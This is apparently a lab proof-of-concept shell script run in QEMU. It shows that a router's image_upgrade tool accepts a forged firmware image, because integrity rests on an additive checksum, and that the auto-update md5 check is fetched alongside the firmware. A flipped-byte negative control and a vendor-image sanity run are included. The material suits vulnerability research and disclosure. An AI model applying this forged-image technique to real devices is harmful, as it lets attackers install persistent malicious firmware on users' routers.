#!/bin/sh
export PATH=/bin:/sbin:/usr/bin:/usr/sbin
BB=/bin/busybox
echo '=== LAB: vendor rcS returned; PoC stage starts ==='
ifconfig lo 127.0.0.1 up
ifconfig eth0 192.168.0.1 netmask 255.255.255.0 up
echo '--- guest identity ---'
echo "uname: `$BB uname -srm 2>&1`"
echo "shell: `$BB id 2>&1`"
echo "version: `sed -n 1p /etc/version 2>&1`"
echo "updater: `md5sum /bin/image_upgrade`"
echo '--- RAM-backed stand-ins for the flash partitions (regular files; QEMU Malta has no RTL819xD MTD) ---'
cp /lab/mtd1.blank /dev/mtdblock1
cp /lab/mtd5.blank /dev/mtdblock5
dd if=/dev/zero of=/dev/mtdblock4 bs=65536 count=256 2>/dev/null
ls -l /dev/mtdblock0 /dev/mtdblock1 /dev/mtdblock4 /dev/mtdblock5
echo '--- PoC inputs carried into the guest ---'
ls -l /lab/poc_evil.bin /lab/poc_bad.bin /lab/vendor.bin
md5sum /lab/poc_evil.bin /lab/poc_bad.bin /lab/vendor.bin
echo '=== [A] bank-0 flash state BEFORE ==='
md5sum /dev/mtdblock0 /dev/mtdblock1
echo '=== [B] FORGED IMAGE -> image_upgrade /lab/poc_evil.bin 0 ==='
image_upgrade /lab/poc_evil.bin 0
echo "image_upgrade rc=$?"
echo '=== [C] bank-0 flash state AFTER forged image ==='
md5sum /dev/mtdblock0 /dev/mtdblock1
echo "expected md5 of the attacker rootfs section: 710e58de3bafbb1ae7f5613fd92654f5  (mtdblock1 has exactly that many bytes)"
echo 'rootfs partition (/dev/mtdblock1), first 16 bytes:'
dd if=/dev/mtdblock1 bs=1 count=16 2>/dev/null | od -A x -t x1 2>&1
echo 'kernel partition (/dev/mtdblock0) @0x14000, first 16 bytes:'
dd if=/dev/mtdblock0 bs=1 skip=81920 count=16 2>/dev/null | od -A x -t x1 2>&1
echo 'kernel section (1350674 bytes) as written to /dev/mtdblock0 @0x14000, then same section of the forged image:'
dd if=/dev/mtdblock0 bs=2 skip=40960 count=675337 2>/dev/null | md5sum
dd if=/lab/poc_evil.bin bs=2 count=675337 2>/dev/null | md5sum
echo "expected md5 of the kernel section: 77caa2fd809a74ca47bb7fa28425da13"
echo '=== [D] NEGATIVE CONTROL: same image, one payload byte flipped (offset 1500000), additive checksum NOT recomputed ==='
md5sum /lab/poc_evil.bin /lab/poc_bad.bin
cp /lab/mtd1.blank /dev/mtdblock1
echo 'flash before the rejected image:'
md5sum /dev/mtdblock0 /dev/mtdblock1
image_upgrade /lab/poc_bad.bin 0
echo "image_upgrade rc=$?"
echo 'flash after the rejected image (unchanged):'
md5sum /dev/mtdblock0 /dev/mtdblock1
echo '=== [E] SANITY: genuine vendor image into bank 1 -> image_upgrade /lab/vendor.bin 1 ==='
image_upgrade /lab/vendor.bin 1
echo "image_upgrade rc=$?"
md5sum /dev/mtdblock5
echo "expected md5 of the vendor rootfs section: 36134f9dfa1e879e3e8d8c68093dedec"
echo '=== [F] cloud auto-update integrity check (autoupdate.sh:10-13): fw.md5 is fetched from the same URL as fw.bin ==='
cp /lab/poc_evil.bin /tmp/fw.bin
echo "92d64d6b1453eaaf4bdb3b3559689c8f  fw.bin" > /tmp/fw.md5
cd /tmp && md5sum -c fw.md5; echo "md5sum -c rc=$?"
echo '=== [G] final flash stand-in hashes ==='
md5sum /dev/mtdblock0 /dev/mtdblock1 /dev/mtdblock4 /dev/mtdblock5
echo '=== LAB: POC DONE ==='
